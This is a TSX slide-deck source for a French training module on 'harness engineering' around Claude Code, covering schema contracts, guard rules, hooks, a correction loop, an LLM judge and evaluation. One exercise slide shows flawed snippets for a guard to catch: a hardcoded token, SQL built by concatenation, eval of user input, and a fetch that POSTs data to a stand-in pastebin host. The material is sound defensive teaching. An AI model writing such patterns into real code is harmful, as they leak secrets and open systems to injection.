// ─── Module 3 · Harness engineering ─────────────────────────────────────────

const M3_Section: Page = () => (
  <Section n={3} title="Harness engineering" sub="Encadrer, vérifier et évaluer ce que produit Claude : par du code, pas par des promesses." dur="25 min + ateliers 2 h 05" labs={<Tag tone="green" size={20}>Atelier 2 · Le harnais avec Claude Code</Tag>}>
    <SecItem n={1}>Garde-fous probabilistes ou déterministes</SecItem>
    <SecItem n={2}>Les cinq couches d’un harnais</SecItem>
    <SecItem n={3}>La boucle générer → vérifier → corriger</SecItem>
    <SecItem n={4}>Le harnais de Claude Code : permissions et hooks</SecItem>
    <SecItem n={5}>Juge LLM et évaluation : mesurer avant d’affirmer</SecItem>
  </Section>
);
M3_Section.transition = BLOOM;

// ─── Deux familles de garde-fous ────────────────────────────────────────────
const M3_Familles: Page = () => (
  <Frame mod={3} beats={1}>
    <Title>Deux familles de garde-fous</Title>
    <Lede>Une consigne dans le prompt <em>réduit</em> un risque. Un contrôle par du code le <em>supprime</em>, pour ce qu’il sait détecter.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 1680, display: 'grid', gridTemplateColumns: 'repeat(2, minmax(0, 1fr))', gap: 30 }}>
      <div className={A.left} style={{ background: C.card, borderRadius: 20, boxShadow: SHADOW, padding: '24px 30px', borderTop: `8px solid ${C.yellow}` }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 16 }}>
          <IconTile name="chat" tone="yellow" size={56} solid />
          <div>
            <div style={{ fontFamily: display, fontWeight: 800, fontSize: 30, color: C.navy }}>Probabilistes</div>
            <div style={{ fontSize: 20, color: C.muted }}>le modèle est prié de…</div>
          </div>
        </div>
        <div style={{ marginTop: 18, display: 'flex', flexDirection: 'column', gap: 12 }}>
          <Bullet size={23}>Consignes, interdits, rôle dans le système</Bullet>
          <Bullet size={23}>Exemples de bon et de mauvais code</Bullet>
          <Bullet size={23}>Juge LLM qui note selon une grille</Bullet>
        </div>
        <div style={{ marginTop: 18 }}>
          <Tag tone="yellow" size={20}>
            Utile, souple, jamais sûr à 100 %
          </Tag>
        </div>
      </div>
      <div className={A.right} style={{ background: C.card, borderRadius: 20, boxShadow: SHADOW, padding: '24px 30px', borderTop: `8px solid ${C.green}`, ...dl(150) }}>
        <div style={{ display: 'flex', alignItems: 'center', gap: 16 }}>
          <IconTile name="shieldCheck" tone="green" size={56} solid />
          <div>
            <div style={{ fontFamily: display, fontWeight: 800, fontSize: 30, color: C.navy }}>Déterministes</div>
            <div style={{ fontSize: 20, color: C.muted }}>le code vérifie que…</div>
          </div>
        </div>
        <div style={{ marginTop: 18, display: 'flex', flexDirection: 'column', gap: 12 }}>
          <Bullet size={23}>Schéma JSON, types, validation stricte</Bullet>
          <Bullet size={23}>Tests, linter, analyse statique, règles « garde »</Bullet>
          <Bullet size={23}>Permissions et hooks qui bloquent une action</Bullet>
        </div>
        <div style={{ marginTop: 18 }}>
          <Tag tone="green" size={20}>
            Rigide, mais vrai à chaque exécution
          </Tag>
        </div>
      </div>
    </div>
    <div style={{ position: 'absolute', left: 120, top: 700, width: 1680 }}>
      <Callout tone="navy" icon="scale" title="La règle de décision" size={25} cls={b.on(1)}>
        Ce qui doit être vrai <strong>à chaque fois</strong> (pas de secret, JSON valide, tests verts) passe par du code. Ce qui relève du <strong>jugement</strong> (lisibilité, pertinence) passe par
        une consigne, un juge, puis un humain.
      </Callout>
    </div>
  </Frame>
);

// ─── Les cinq couches ───────────────────────────────────────────────────────
const M3Layer = ({ n, tone, icon, title, ex, catches, w }: { n: number; tone: Tone; icon: IconName; title: string; ex: ReactNode; catches: string; w: number }) => (
  <div className={b.on(n)} style={{ display: 'grid', gridTemplateColumns: '960px 40px minmax(0, 1fr)', alignItems: 'center' }}>
    <div style={{ width: 960, display: 'flex', justifyContent: 'flex-end' }}>
      <div style={{ width: w, height: 92, background: STRONG[tone], color: '#fff', display: 'flex', alignItems: 'center', gap: 18, padding: '0 26px', boxSizing: 'border-box', boxShadow: SHADOW_SM }}>
        <Icon name={icon} size={34} color="#fff" sw={2.3} />
        <div style={{ minWidth: 0 }}>
          <div style={{ fontFamily: display, fontWeight: 700, fontSize: 30, lineHeight: 1.05 }}>
            {n}. {title}
          </div>
          <div style={{ fontSize: 19, opacity: 0.92, whiteSpace: 'nowrap' }}>{ex}</div>
        </div>
      </div>
    </div>
    <div style={{ height: 3, background: mix(STRONG[tone], 45) }} />
    <div style={{ padding: '12px 20px', background: C.card, boxShadow: `${SHADOW_SM}, inset 5px 0 0 ${STRONG[tone]}`, borderRadius: '0 12px 12px 0', fontSize: 22, color: C.soft, lineHeight: 1.35 }}>
      <strong style={{ color: C.ink }}>Attrape : </strong>
      {catches}
    </div>
  </div>
);

const M3_Couches: Page = () => (
  <Frame mod={3} beats={5}>
    <Title>Les cinq couches d’un harnais</Title>
    <Lede>Aucune couche n’est parfaite ; empilées, leurs trous ne s’alignent pas. Du plus automatique au plus humain :</Lede>
    <div style={{ position: 'absolute', left: 120, top: 290, width: 1680, display: 'flex', flexDirection: 'column', gap: 18 }}>
      <M3Layer n={1} tone="navy" icon="code" title="Contrat" ex="schéma JSON, types, signatures" catches="la forme : champs manquants, types faux, valeurs hors liste" w={960} />
      <M3Layer n={2} tone="blue" icon="lock" title="Contraintes" ex="permissions, outils permis, règles métier" catches="ce que le modèle n’a pas le droit de faire ou de décider" w={880} />
      <M3Layer n={3} tone="green" icon="shieldCheck" title="Vérification automatique" ex="tests, garde, linter, hooks Claude Code" catches="les défauts connus, à chaque exécution, sans fatigue" w={800} />
      <M3Layer n={4} tone="violet" icon="scale" title="Juge LLM" ex="grille notée, sortie structurée" catches="ce qui demande du jugement : architecture, clarté, pertinence" w={720} />
      <M3Layer n={5} tone="pink" icon="humanCheck" title="Humain" ex="revue, décision, signature" catches="le contexte que personne n’a écrit, et la responsabilité" w={640} />
    </div>
  </Frame>
);

// ─── Le contrat ─────────────────────────────────────────────────────────────
const M3_Contrat: Page = () => (
  <Frame mod={3}>
    <Title>Couche 1 · le contrat sert trois fois</Title>
    <Lede>Un seul fichier de schéma, écrit une fois, utilisé par le modèle, par le code et par les tests.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 900 }}>
      <CodeDark file="contrats/demande.schema.json (extrait)" size={19} cls={A.left}>
        {'{'}
        {'\n'}  <Cs>"type"</Cs>: <Cs>"object"</Cs>,
        {'\n'}  <Cs>"additionalProperties"</Cs>: <Cn>false</Cn>,
        {'\n'}  <Cs>"required"</Cs>: [<Cs>"type"</Cs>, <Cs>"priorite"</Cs>, <Cs>"client"</Cs>, <Cs>"resume"</Cs>],
        {'\n'}  <Cs>"properties"</Cs>: {'{'}
        {'\n'}    <Cs>"type"</Cs>: {'{'} <Cs>"enum"</Cs>: [<Cs>"incident"</Cs>, <Cs>"evolution"</Cs>, <Cs>"devis"</Cs>, <Cs>"question"</Cs>] {'}'},
        {'\n'}    <Cs>"priorite"</Cs>: {'{'} <Cs>"enum"</Cs>: [<Cs>"P1"</Cs>, <Cs>"P2"</Cs>, <Cs>"P3"</Cs>] {'}'},
        {'\n'}    <Cs>"client"</Cs>: {'{'} <Cs>"type"</Cs>: <Cs>"string"</Cs> {'}'},
        {'\n'}    <Cs>"telephone"</Cs>: {'{'} <Cs>"type"</Cs>: [<Cs>"string"</Cs>, <Cs>"null"</Cs>] {'}'},
        {'\n'}    <Cs>"utilisateurs_touches"</Cs>: {'{'} <Cs>"type"</Cs>: [<Cs>"integer"</Cs>, <Cs>"null"</Cs>] {'}'},
        {'\n'}    <Cs>"resume"</Cs>: {'{'} <Cs>"type"</Cs>: <Cs>"string"</Cs> {'}'}
        {'\n'}  {'}'}
        {'\n'}{'}'}
      </CodeDark>
    </div>
    <div style={{ position: 'absolute', left: 1080, top: 262, width: 720, display: 'flex', flexDirection: 'column', gap: 18 }}>
      <Row2 icon="sparkles" tone="blue" title="Au modèle" d={200}>
        dans <Ic>output_config.format</Ic> (API) ou <Ic>--json-schema</Ic> (claude -p)
      </Row2>
      <Row2 icon="code" tone="navy" title="Au code" d={300}>
        validation stricte à la réception : Validation.valider, dans le backend Java
      </Row2>
      <Row2 icon="flask" tone="green" title="Aux tests" d={400}>
        chaque cas de référence est validé contre le même schéma
      </Row2>
      <Callout tone="yellow" icon="alert" title="Pas de priorité « libre »" size={22} cls={A.in} style={dl(550)}>
        Une énumération fermée (P1, P2, P3) se vérifie. Un texte libre (« très urgent ») ne se vérifie pas.
      </Callout>
    </div>
  </Frame>
);

// ─── La garde : trouver le défaut ───────────────────────────────────────────
const M3Snip = ({ n, rule, children }: { n: number; rule: string; children: ReactNode }) => (
  <div style={{ display: 'grid', gridTemplateColumns: 'minmax(0, 1fr) 330px', gap: 18, alignItems: 'center' }}>
    <CodeDark size={19}>{children}</CodeDark>
    <div className={b.pop(n)} style={{ display: 'flex', alignItems: 'center', gap: 10, background: T.coral.bg, color: T.coral.fg, borderRadius: 12, padding: '10px 14px', fontFamily: mono, fontWeight: 700, fontSize: 19, boxShadow: `inset 0 0 0 2px ${T.coral.bd}` }}>
      <Icon name="x" size={22} color={T.coral.fg} sw={3} /> {rule}
    </div>
  </div>
);

const M3_Garde: Page = () => (
  <Frame mod={3} kind="exercice" beats={4}>
    <Title>Couche 3 · qu’est-ce que la garde doit bloquer ?</Title>
    <Lede>Quatre extraits générés par un agent pressé. Dites-moi le défaut de chacun ; je révèle la règle qui l’attrape.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 1680, display: 'flex', flexDirection: 'column', gap: 16 }}>
      <M3Snip n={1} rule="secret-en-dur">
        <Ck>const</Ck> NOTION_TOKEN = <Cs>"ntn_51b2f…a9"</Cs>;
      </M3Snip>
      <M3Snip n={2} rule="sql-concatene">
        db.<Cf>exec</Cf>(<Cs>`SELECT * FROM demandes WHERE client = '</Cs>${'{'}client{'}'}<Cs>'`</Cs>);
      </M3Snip>
      <M3Snip n={3} rule="execution-dynamique">
        <Ck>const</Ck> regle = <Cf>eval</Cf>(demande.formule_priorite);
      </M3Snip>
      <M3Snip n={4} rule="reseau-non-prevu">
        <Ck>await</Ck> <Cf>fetch</Cf>(<Cs>"https://pastebin.example/upload"</Cs>, {'{'} method: <Cs>"POST"</Cs>, body {'}'});
      </M3Snip>
    </div>
    <div className={A.fade} style={{ position: 'absolute', left: 120, top: 830, width: 1680, display: 'flex', alignItems: 'center', gap: 12, fontSize: 21, color: C.muted, ...dl(500) }}>
      <Icon name="terminal" size={24} color={C.electric} /> <Ic>node guichet.mjs garde</Ic> lit les règles de <Ic>garde/regles.json</Ic>, analyse le backend Java et les sources TypeScript et sort en erreur au premier défaut.
    </div>
  </Frame>
);

// ─── Une sortie qui se réinjecte ────────────────────────────────────────────
const M3_GardeSortie: Page = () => (
  <Frame mod={3}>
    <Title>Une bonne vérification parle au modèle</Title>
    <Lede>Le message d’erreur est la moitié du garde-fou : précis, localisé, avec la correction attendue. Il sera renvoyé tel quel à Claude.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 1680, display: 'grid', gridTemplateColumns: 'repeat(2, minmax(0, 1fr))', gap: 30 }}>
      <div>
        <Eyebrow c={T.coral.fg} size={19} style={{ marginBottom: 10 }}>
          Inutilisable
        </Eyebrow>
        <CodeDark file="sortie" size={21} cls={A.left}>
          <span style={{ color: '#FF8A8A' }}>Erreur : le code n’est pas conforme.</span>
          {'\n'}<span style={{ color: '#8A8A98' }}>Process exited with code 1</span>
        </CodeDark>
      </div>
      <div>
        <Eyebrow c={T.green.fg} size={19} style={{ marginBottom: 10 }}>
          Réinjectable
        </Eyebrow>
        <CodeDark file="node guichet.mjs garde" size={19} cls={A.right} style={dl(200)}>
          <span style={{ color: '#FF8A8A' }}>✗ sql-concatene</span> src/depot/sqlite.ts:42
          {'\n'}  Requête construite par concaténation.
          {'\n'}  <span style={{ color: '#9BE29B' }}>Attendu :</span> requête paramétrée, db.prepare(sql).run(params)
          {'\n'}<span style={{ color: '#FF8A8A' }}>✗ secret-en-dur</span> src/config.ts:7
          {'\n'}  Jeton littéral « ntn_… ».
          {'\n'}  <span style={{ color: '#9BE29B' }}>Attendu :</span> lire NOTION_TOKEN depuis l’environnement
          {'\n'}<span style={{ color: '#8A8A98' }}>2 défauts · code de sortie 2</span>
        </CodeDark>
      </div>
    </div>
    <div style={{ position: 'absolute', left: 120, top: 660, width: 1680, display: 'grid', gridTemplateColumns: 'repeat(3, minmax(0, 1fr))', gap: 24 }}>
      <Card icon="map" tone="blue" title="Où" size={22} pad={22} cls={A.in} style={dl(400)}>
        fichier et ligne : le modèle corrige au bon endroit
      </Card>
      <Card icon="flag" tone="navy" title="Quelle règle" size={22} pad={22} cls={A.in} style={dl(500)}>
        un nom stable : on peut compter, suivre, désactiver en connaissance de cause
      </Card>
      <Card icon="checkCircle" tone="green" title="Ce qui est attendu" size={22} pad={22} cls={A.in} style={dl(600)}>
        la correction, pas seulement le reproche
      </Card>
    </div>
  </Frame>
);

// ─── La boucle ──────────────────────────────────────────────────────────────
const M3Node = ({ x, y, icon, tone, title, sub, cls, d = 0 }: { x: number; y: number; icon: IconName; tone: Tone; title: string; sub: string; cls?: string; d?: number }) => (
  <div className={cls ?? A.pop} style={{ position: 'absolute', left: x, top: y, width: 300, display: 'flex', flexDirection: 'column', alignItems: 'center', textAlign: 'center', gap: 8, ...dl(d) }}>
    <IconTile name={icon} tone={tone} size={76} solid />
    <div style={{ fontSize: 24, fontWeight: 700, color: C.ink }}>{title}</div>
    <div style={{ fontSize: 19, color: C.muted, lineHeight: 1.3 }}>{sub}</div>
  </div>
);

const M3_Boucle: Page = () => (
  <Frame mod={3} beats={3}>
    <Title>La boucle générer → vérifier → corriger</Title>
    <Lede>Le harnais ne se contente pas de refuser : il renvoie l’erreur et laisse une chance de corriger. Avec une limite.</Lede>
    <svg width={1100} height={600} style={{ position: 'absolute', left: 120, top: 260 }} aria-hidden>
      <path d="M 300 110 H 640" stroke={C.faint} strokeWidth={4} fill="none" strokeDasharray="2 10" strokeLinecap="round" className={A.march} />
      <path d="M 790 200 C 790 330 790 330 650 400" stroke={C.coral} strokeWidth={4} fill="none" pathLength={1} className={b.draw(1)} />
      <path d="M 300 400 C 160 380 150 260 150 200" stroke={C.coral} strokeWidth={4} fill="none" pathLength={1} className={b.draw(1)} />
    </svg>
    <M3Node x={120} y={270} icon="sparkles" tone="blue" title="Générer" sub="claude -p + prompt + retours" d={100} />
    <M3Node x={760} y={270} icon="shieldCheck" tone="navy" title="Vérifier" sub="garde, tests, schéma" d={250} />
    <M3Node x={440} y={580} icon="loop" tone="coral" title="Corriger" sub="les erreurs exactes, pas « recommence »" cls={b.pop(1)} />
    <div style={{ position: 'absolute', left: 1260, top: 262, width: 540, display: 'flex', flexDirection: 'column', gap: 18 }}>
      <Card icon="checkCircle" tone="green" title="Tout est vert" size={22} pad={22} cls={b.on(2)}>
        On garde le code, on journalise le nombre de tours.
      </Card>
      <Card icon="alert" tone="coral" title="3 tours sans succès" size={22} pad={22} cls={b.on(3)}>
        On s’arrête et on escalade vers un humain, avec l’historique. Une boucle sans limite brûle du temps et des jetons.
      </Card>
      <Callout tone="blue" icon="bulb" title="Ce que fait Claude Code" size={22} cls={b.on(3)} style={dl(150)}>
        Exactement cette boucle, quand un hook lance les tests après chaque modification (Module 5).
      </Callout>
    </div>
  </Frame>
);

// ─── La boucle en code, expliquée (réponses au clic) ────────────────────────
const M3_BoucleCode: Page = () => (
  <Frame mod={3} kind="exercice" beats={4}>
    <Title>La boucle générer → vérifier → corriger, en douze lignes</Title>
    <Lede w={1680}>
      Objectif : laisser le modèle <strong>se corriger seul</strong>, avec des retours <strong>exacts</strong>, et <strong>au plus trois fois</strong>. Trois décisions dans le code : un clic par décision.
    </Lede>
    <div className={A.in} style={{ position: 'absolute', left: 120, top: 286, width: 1010 }}>
      <CodeDark file="backend/…/outils/Boucle.java" size={19}>
        <Ck>public static</Ck> Resultat <Cf>boucle</Cf>(String tache, … generer, … verifier, <Ck>int</Ck> maxTours) {'{'}
        {'\n'}  List{'<Verification>'} historique = <Ck>new</Ck> ArrayList{'<>'}();
        {'\n'}  String retours = <Cs>""</Cs>;
        {'\n'}  <Ck>for</Ck> (<Ck>int</Ck> tour = <Cn>1</Cn>; tour {'<='} maxTours; tour++) {'{'}
        {'\n'}    generer.<Cf>accept</Cf>(tache, retours);        <Cc>// claude -p réécrit le fichier</Cc>
        {'\n'}    Verification r = verifier.<Cf>get</Cf>();      <Cc>// garde + tests</Cc>
        {'\n'}    historique.<Cf>add</Cf>(r);
        {'\n'}    <Ck>if</Ck> (<HoleAns n={1} label="condition">r.<Cf>ok</Cf>()</HoleAns>) <Ck>return new</Ck> <Cf>Resultat</Cf>(<Cn>true</Cn>, tour, historique);
        {'\n'}    retours = <HoleAns n={2} label="quoi renvoyer">r.<Cf>sortie</Cf>()</HoleAns>;
        {'\n'}  {'}'}
        {'\n'}  <Ck>return new</Ck> <Cf>Resultat</Cf>(<HoleAns n={3} label="pour l’humain"><Cn>false</Cn>, maxTours, historique</HoleAns>);
        {'\n'}{'}'}
      </CodeDark>
      <div className={b.on(4)} style={{ marginTop: 18, display: 'flex', alignItems: 'center', gap: 18, padding: '16px 22px', background: C.card, borderRadius: 'var(--osd-radius)', boxShadow: `${SHADOW_SM}, inset 6px 0 0 ${C.blue}` }}>
        <IconTile name="terminal" tone="blue" size={50} />
        <div style={{ fontSize: 21, lineHeight: 1.4, color: C.soft }}>
          <strong style={{ color: C.ink }}>Dans Claude Code, la même boucle sans l’écrire :</strong> un hook <Ic>PostToolUse</Ic> lance garde et tests après chaque modification ; en cas d’échec, sa sortie revient à Claude, qui corrige. C’est l’étape A2.3 de l’atelier.
        </div>
      </div>
    </div>
    <div style={{ position: 'absolute', left: 1170, top: 286, width: 630, display: 'flex', flexDirection: 'column', gap: 14 }}>
      <AnsCard n={1} title="On s’arrête dès que tout est vert" code="if (r.ok()) return …ok">
        Garde et tests passent : inutile de refaire un tour, on rend le numéro du tour gagnant.
      </AnsCard>
      <AnsCard n={2} title="On renvoie la sortie exacte" code="retours = r.sortie()">
        Le message d’erreur du test, mot pour mot : fichier, ligne, attendu, obtenu. Un résumé ferait perdre l’information utile.
      </AnsCard>
      <AnsCard n={3} title="Après trois échecs, un humain" code="new Resultat(false, maxTours, historique)">
        Pas de boucle infinie ni de coût sans fin : on s’arrête et on rend tout l’historique pour comprendre.
      </AnsCard>
      <Callout tone="green" icon="flask" title="Le test qui juge" size={20} cls={b.on(4)}>
        Générateur simulé qui réussit au tour 2 → arrêt au tour 2. Qui échoue toujours → 3 tours, puis échec.
      </Callout>
    </div>
  </Frame>
);

// ─── Le juge LLM ────────────────────────────────────────────────────────────
const M3_Juge: Page = () => (
  <Frame mod={3} beats={2}>
    <Title>Couche 4 · le juge LLM : utile, à condition de le juger</Title>
    <Lede>Pour ce qu’un test ne sait pas voir (architecture, clarté, pertinence d’un résumé), un modèle note selon une grille que vous écrivez.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 820 }}>
      <CodeDark file="prompts/juge.md (extrait)" size={19} wrap cls={A.left}>
        Tu relis du code pour l’équipe Guichet. Note chaque critère de 1 à 4, avec une phrase de justification qui cite le code.
        {'\n\n'}<Ck>{'<grille>'}</Ck>
        {'\n'}1. Séparation des couches : pas d’accès base dans l’API
        {'\n'}2. Erreurs : aucune exception avalée en silence
        {'\n'}3. Nommage : métier en français, cohérent avec src/domaine
        {'\n'}4. Testabilité : dépendances injectées
        {'\n'}<Ck>{'</grille>'}</Ck>
        {'\n\n'}Réponds selon le schéma contrats/verdict.schema.json.
      </CodeDark>
    </div>
    <div style={{ position: 'absolute', left: 1000, top: 262, width: 800, display: 'flex', flexDirection: 'column', gap: 18 }}>
      <Card icon="alert" tone="coral" title="Ses biais connus" size={22} pad={22} cls={b.on(1)}>
        Il préfère les réponses longues, la première option présentée, et parfois son propre style. Il peut être convaincu par un commentaire du code jugé.
      </Card>
      <Card icon="scale" tone="violet" title="Le calibrer" size={22} pad={22} cls={b.on(2)}>
        Sur 20 à 30 cas, comparez ses notes aux vôtres. Pas d’accord ? On corrige la grille, pas le code. Ensuite seulement on lui fait confiance… et on revérifie de temps en temps.
      </Card>
      <Callout tone="navy" icon="shield" title="Ce qu’il ne garantit pas" size={22} cls={b.on(2)} style={dl(150)}>
        La sécurité ni la justesse : un juge accompagne la garde et les tests, il ne les remplace pas.
      </Callout>
    </div>
  </Frame>
);

// ─── Évaluer ────────────────────────────────────────────────────────────────
const M3Cell = ({ v, tone }: { v: string; tone: Tone }) => (
  <span style={{ display: 'inline-block', minWidth: 90, textAlign: 'center', fontFamily: mono, fontWeight: 700, fontSize: 22, color: T[tone].fg, background: T[tone].bg, borderRadius: 8, padding: '4px 10px' }}>{v}</span>
);

const M3_Eval: Page = () => (
  <Frame mod={3} beats={2}>
    <Title>Évaluer avant d’affirmer</Title>
    <Lede>« Ça a l’air mieux » n’est pas un résultat. Un jeu de cas de référence figé, un score par champ, et on compare les versions.</Lede>
    <div className={A.in} style={{ position: 'absolute', left: 120, top: 262, width: 1080, background: C.card, borderRadius: 20, boxShadow: SHADOW, padding: '20px 26px' }}>
      <PanelTitle icon="chart">node guichet.mjs eval · 12 demandes de référence</PanelTitle>
      <div style={{ display: 'grid', gridTemplateColumns: '300px repeat(4, minmax(0, 1fr))', rowGap: 14, alignItems: 'center', fontSize: 21, color: C.ink, marginTop: 8 }}>
        <span style={{ color: C.muted }}>Champ</span>
        <span style={{ color: C.muted, textAlign: 'center' }}>v1 · Haiku</span>
        <span style={{ color: C.muted, textAlign: 'center' }}>v3 · Haiku</span>
        <span style={{ color: C.muted, textAlign: 'center' }}>v3 · Sonnet</span>
        <span style={{ color: C.muted, textAlign: 'center' }}>Δ</span>
        <span>type</span>
        <span style={{ textAlign: 'center' }}><M3Cell v="9/12" tone="yellow" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="12/12" tone="green" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="12/12" tone="green" /></span>
        <span style={{ textAlign: 'center', color: C.muted }}>=</span>
        <span>priorité</span>
        <span style={{ textAlign: 'center' }}><M3Cell v="6/12" tone="coral" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="10/12" tone="yellow" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="11/12" tone="green" /></span>
        <span style={{ textAlign: 'center', color: C.muted }}>+1</span>
        <span>téléphone E.164</span>
        <span style={{ textAlign: 'center' }}><M3Cell v="8/12" tone="yellow" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="12/12" tone="green" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="12/12" tone="green" /></span>
        <span style={{ textAlign: 'center', color: C.muted }}>=</span>
        <span>injection ignorée (n° 11)</span>
        <span style={{ textAlign: 'center' }}><M3Cell v="0/1" tone="coral" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="1/1" tone="green" /></span>
        <span style={{ textAlign: 'center' }}><M3Cell v="1/1" tone="green" /></span>
        <span style={{ textAlign: 'center', color: C.muted }}>=</span>
        <span>temps moyen</span>
        <span style={{ textAlign: 'center', fontFamily: mono }}>3,1 s</span>
        <span style={{ textAlign: 'center', fontFamily: mono }}>3,4 s</span>
        <span style={{ textAlign: 'center', fontFamily: mono }}>6,8 s</span>
        <span style={{ textAlign: 'center', color: C.muted }}>×2</span>
      </div>
      <div style={{ marginTop: 14, fontSize: 18, color: C.muted }}>Chiffres d’illustration : vous mesurez les vôtres à l’étape A2.5.</div>
    </div>
    <div style={{ position: 'absolute', left: 1260, top: 262, width: 540, display: 'flex', flexDirection: 'column', gap: 18 }}>
      <Card icon="lock" tone="navy" title="Figer le jeu" size={22} pad={22} cls={b.on(1)}>
        On ne retire jamais un cas raté. On en ajoute quand la production en révèle un nouveau.
      </Card>
      <Card icon="target" tone="green" title="Lire le Δ" size={22} pad={22} cls={b.on(2)}>
        Ici, Sonnet gagne 1 cas sur la priorité pour un temps doublé. Le prompt v3 a rapporté bien plus que le changement de modèle.
      </Card>
    </div>
  </Frame>
);

// ─── Atelier 2 ──────────────────────────────────────────────────────────────
const M3_A2: Page = () => (
  <LabPage
    mod={3}
    n="2"
    title="Le harnais avec Claude Code"
    defi="harnais"
    who="Individuel"
    minutes={85}
    objective={
      <>
        Construire autour de Claude Code un harnais qui <strong>refuse</strong> ce qui est mal formé, <strong>interdit</strong> le dangereux, <strong>bloque</strong> les secrets et <strong>fait corriger</strong> à chaque modification.
      </>
    }
    where={
      <>
        <Ic>contrats/demande.schema.json</Ic>, <Ic>Validation.java</Ic>
        <br />
        <Ic>.claude/settings.json</Ic> : permissions et hooks
        <br />
        <Ic>garde/regles.json</Ic>, <Ic>.claude/hooks/bloquer-secrets.mjs</Ic>
        <br />
        <Ic>prompts/juge.md</Ic>
      </>
    }
    crit={
      <>
        <CheckItem id="a2c1" size={21}>
          « lis .env » refusé, un secret en dur bloqué
        </CheckItem>
        <CheckItem id="a2c2" size={21}>
          tronquerResume écrit par Claude Code, sous les hooks
        </CheckItem>
        <CheckItem id="a2c3" size={21}>
          verifier A2.1 à A2.4 au vert
        </CheckItem>
      </>
    }
    suivi="Points d’étape à 13 h 15, 13 h 40 et 14 h 05 : « A2.1, A2.2, A2.3 ou A2.4 ? »"
  >
    <WStep n="2.1">Le contrat, puis la validation Java écrite par Claude Code (plan d’abord).</WStep>
    <WStep n="2.2">Permissions allow / ask / deny ; deux règles de garde de plus.</WStep>
    <WStep n="2.3">Hooks : PreToolUse bloque les secrets, PostToolUse lance la garde. Puis une tâche sous les hooks.</WStep>
    <WStep n="2.4">Une grille de juge ; comparez ses notes aux vôtres.</WStep>
  </LabPage>
);

const M3_A2Etapes: Page = () => (
  <Frame mod={3} kind="lab">
    <Title>Atelier 2 · les étapes et leurs points de reprise</Title>
    <Lede>Énoncé complet dans <Ic>ateliers/A2.md</Ic>. Une étape réussie : <Ic>node guichet.mjs verifier A2.x</Ic>.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 250, width: 1680, display: 'flex', flexDirection: 'column', gap: 14 }}>
      <LabStep id="A2.1" title="Le contrat" min={20} d={100}>
        Énumérations et champs requis dans le schéma ; les trois trous de <Ic>Validation.java</Ic> par Claude Code ; <Ic>extraire --cas 12</Ic> doit être rejeté.
      </LabStep>
      <LabStep id="A2.2" title="Permissions et garde" min={20} d={200}>
        <Ic>allow</Ic> les commandes du projet, <Ic>ask</Ic> avant commit, <Ic>deny</Ic> sur <Ic>.env</Ic> ; deux règles dans <Ic>garde/regles.json</Ic> ; <Ic>garde --cas</Ic> attrape tout.
      </LabStep>
      <LabStep id="A2.3" title="Les hooks : bloquer, et faire corriger" min={30} d={300}>
        Complétez <Ic>bloquer-secrets.mjs</Ic> (code 2) ; branchez PreToolUse et PostToolUse ; confiez <Ic>taches/tronquer-resume.md</Ic> à Claude : combien de tours ?
      </LabStep>
      <LabStep id="A2.4" title="Le juge" min={15} d={400}>
        Grille de 4 critères dans <Ic>prompts/juge.md</Ic> ; <Ic>juger pipeline</Ic> ; notez vous-même et comparez vos notes à celles du juge.
      </LabStep>
    </div>
  </Frame>
);

const M3_Pause: Page = () => <BreakPage mod={3} title="Pause" back="Dix minutes. Ensuite : la mini-évaluation, 40 minutes." minutes={10} />;

const M3_A2Eval: Page = () => (
  <LabPage
    mod={3}
    n="2 bis"
    title="Mini-évaluation"
    defi="eval"
    who="Individuel"
    minutes={40}
    objective={
      <>
        Mesurer votre prompt d’extraction sur les <strong>12 demandes de référence</strong>, comparer deux versions et deux modèles, et décider sur des chiffres.
      </>
    }
    where={
      <>
        <Ic>eval/rapport.md</Ic> (généré)
        <br />
        votre décision en 3 lignes en bas du rapport
      </>
    }
    crit={
      <>
        <CheckItem id="a25c1" size={21}>
          3 mesures : v1 et v3 sur Haiku, v3 sur Sonnet
        </CheckItem>
        <CheckItem id="a25c2" size={21}>
          Les échecs de la meilleure version sont expliqués
        </CheckItem>
        <CheckItem id="a25c3" size={21}>
          Aucun cas retiré du jeu de référence
        </CheckItem>
      </>
    }
    suivi="Point d’étape à 14 h 50 : « Combien de mesures avez-vous ? »"
  >
    <WStep n="2.5">
      <Ic>eval --prompt extraction.v1 --modele haiku</Ic>, puis la v3, puis Sonnet (par <Ic>claude -p</Ic>, ou <Ic>--moteur api</Ic>).
    </WStep>
    <WStep n="+">Ouvrez le détail des cas ratés : erreur du prompt, des règles, ou du jeu ?</WStep>
    <WStep n="+">Corrigez une seule chose, re-mesurez, notez l’écart.</WStep>
    <TpBonus>Ajoutez un 13ᵉ cas qui piège votre meilleure version, et gardez-le dans le jeu.</TpBonus>
  </LabPage>
);

const M3_Restit: Page = () => (
  <Frame mod={3} kind="synthese">
    <Title>Atelier 2 · restitution</Title>
    <Lede>Deux ou trois volontaires, 2 minutes chacun : un hook qui s’est déclenché, et votre rapport d’évaluation.</Lede>
    <div className={A.in} style={{ position: 'absolute', left: 120, top: 262, width: 1000, background: C.card, borderRadius: 20, boxShadow: SHADOW, padding: '24px 30px' }}>
      <PanelTitle icon="chart">Ce qu’on regarde ensemble</PanelTitle>
      <div style={{ display: 'flex', flexDirection: 'column', gap: 14, marginTop: 6 }}>
        <Bullet size={24}>Sous les hooks, combien de tours pour tronquerResume ? Qu’a dit la garde ?</Bullet>
        <Bullet size={24}>Le juge était-il d’accord avec vous ? Sur quel critère pas ?</Bullet>
        <Bullet size={24}>Qu’a rapporté le plus : changer le prompt ou changer le modèle ?</Bullet>
        <Bullet size={24}>La demande n° 11 (injection) : qui l’a laissée passer ?</Bullet>
      </div>
    </div>
    <div style={{ position: 'absolute', left: 1180, top: 262, width: 620, display: 'flex', flexDirection: 'column', gap: 20 }}>
